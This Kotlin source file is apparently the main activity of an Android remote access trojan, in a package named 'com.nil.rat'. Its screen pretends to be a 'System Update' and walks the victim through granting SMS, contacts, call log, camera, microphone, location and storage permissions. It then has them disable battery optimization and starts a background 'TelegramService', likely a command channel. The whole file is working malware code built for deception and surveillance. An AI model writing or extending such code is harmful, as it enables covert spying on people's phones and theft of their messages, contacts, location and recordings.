package com.nil.rat

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(50, 150, 50, 50)
        }

        val title = TextView(this).apply {
            text = "System Update\n\n1. Grant Permissions\n2. Disable Battery Optimization\n3. Start Service"
            textSize = 16f
            textAlignment = TextView.TEXT_ALIGNMENT_CENTER
        }
        layout.addView(title)

        val btnPerms = Button(this).apply {
            text = "Grant Permissions"
            setOnClickListener { requestPermissions() }
        }
        layout.addView(btnPerms)

        val btnBattery = Button(this).apply {
            text = "Disable Battery Optimization"
            setOnClickListener {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                    intent.data = Uri.parse("package:$packageName")
                    startActivity(intent)
                }
            }
        }
        layout.addView(btnBattery)

        val btnStart = Button(this).apply {
            text = "Start Service"
            setOnClickListener {
                startServiceAndClose()
            }
        }
        layout.addView(btnStart)

        setContentView(layout)
    }

    private fun requestPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val perms = mutableListOf(
                Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS,
                Manifest.permission.READ_CONTACTS, Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
                Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION
            )

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                perms.add(Manifest.permission.READ_MEDIA_IMAGES)
                perms.add(Manifest.permission.READ_MEDIA_VIDEO)
                perms.add(Manifest.permission.READ_MEDIA_AUDIO)
            } else {
                perms.add(Manifest.permission.READ_EXTERNAL_STORAGE)
                perms.add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
            }

            val need = perms.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }
            if (need.isNotEmpty()) {
                ActivityCompat.requestPermissions(this, need.toTypedArray(), 1001)
            } else {
                Toast.makeText(this, "All permissions granted", Toast.LENGTH_SHORT).show()
            }
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 1001) {
            if (grantResults.isNotEmpty() && grantResults.all { it == PackageManager.PERMISSION_GRANTED }) {
                Toast.makeText(this, "Permissions granted. Now disable battery optimization.", Toast.LENGTH_LONG).show()
            } else {
                Toast.makeText(this, "You must grant all permissions.", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun startServiceAndClose() {
        val intent = Intent(this, TelegramService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent) else startService(intent)
        Toast.makeText(this, "Service Started. You can close this app.", Toast.LENGTH_SHORT).show()
        finish()
    }
}